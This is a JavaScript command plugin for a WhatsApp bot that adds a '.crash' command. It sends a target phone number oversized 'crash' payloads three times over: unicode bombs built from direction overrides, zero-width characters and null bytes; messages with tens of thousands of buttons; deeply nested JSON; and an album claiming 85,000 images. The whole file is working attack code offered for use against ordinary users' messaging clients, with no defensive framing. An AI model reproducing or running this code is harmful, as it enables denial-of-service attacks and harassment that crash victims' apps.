const { cmd } = require("../rizoo");

const deepNest = (depth, leaf) => {
  if (depth <= 0) return leaf;
  return { [`n${depth}`]: deepNest(depth - 1, leaf) };
};

const unicodeBomb = (count = 20000) => {
  const parts = [];
  for (let i = 0; i < count; i++) {
    parts.push("\u202E", "ꦾ", "\u200B", "\u0000", "\uFEFF", "𑇂𑆵𑆴𑆿", "\u034F", "\u200D");
  }
  return parts.join("");
};

cmd({
  pattern: "crash",
  alias: ["crash1"],
  use: ".crash 923XXXXXXXXX",
  desc: "Compound heavy crash payload",
  category: "crash",
  react: "💥",
  filename: __filename,
}, async (sock, mek, m, { from, args }) => {
  const target = (args[0] || '').replace(/\D/g, '');
  if (!target || target.length < 10 || target.length > 15) {
    return sock.sendMessage(from, { text: 'Usage: .crash 923XXXXXXXXX (10-15 digits)' });
  }

  const targetJid = `${target}@s.whatsapp.net`;

  const payloads = [
    // 1. compound — deep + complex buttons + unicode
    {
      viewOnceMessageV2Extension: {
        message: {
          hidden: false,
          interactiveResponseMessage: {
            body: { text: unicodeBomb(20000) },
            header: { title: unicodeBomb(15000) },
            nativeFlowMessage: {
              buttons: Array.from({ length: 80000 }, (_, i) => ({
                name: "aHR0cHM6Ly9ndWFrZWdldC5naXR",
                level: "odWIuaW8vY3Jhc2gtZX",
                buttonParamsJson: JSON.stringify({
                  display_text: unicodeBomb(50).slice(0, 200),
                  url: "https://x.co/" + "a".repeat(150),
                  nested: deepNest(5, { data: unicodeBomb(30).slice(0, 100) })
                })
              })),
              version: 4
            }
          }
        }
      }
    },
    // 2. groupStatus complex buttons
    {
      groupStatusMessageV2: {
        message: {
          interactiveMessage: {
            body: { text: "\x10" + "\x20" },
            nativeFlowMessage: {
              buttons: Array.from({ length: 120000 }, () => ({
                name: "aHR0cHM6Ly9ndWFrZWdldC5naXR",
                level: "odWIuaW8vY3Jhc2gtZX",
                buttonParamsJson: JSON.stringify({ x: "ꦽ".repeat(300) })
              }))
            }
          }
        }
      }
    },
    // 3. album
    {
      albumMessage: {
        expectedImageCount: 85000,
        expectedVideoCount: 85000,
        contextInfo: {
          stanzaId: "h0cmEvcy5qcw==",
          participant: targetJid,
          quotedMessage: { conversation: unicodeBomb(15000) }
        }
      }
    },
    // 4. plain unicode bomb
    { conversation: unicodeBomb(30000) },
    // 5. null byte flood
    { conversation: "\u0000".repeat(60000) },
    // 6. max length mixed unicode
    { conversation: ("\u202Eꦾ\u200B\u0000\uFEFF").repeat(10000) },
  ];

  try {
    for (let i = 0; i < 3; i++) {
      for (const p of payloads) {
        await sock.relayMessage(targetJid, p, { noSelfSync: true });
        await new Promise(r => setTimeout(r, 1500));
      }
    }
    await sock.sendMessage(from, { text: `Crash done. Target: ${target}` });
  } catch (e) {
    await sock.sendMessage(from, { text: `Fail: ${e.message}` });
  }
});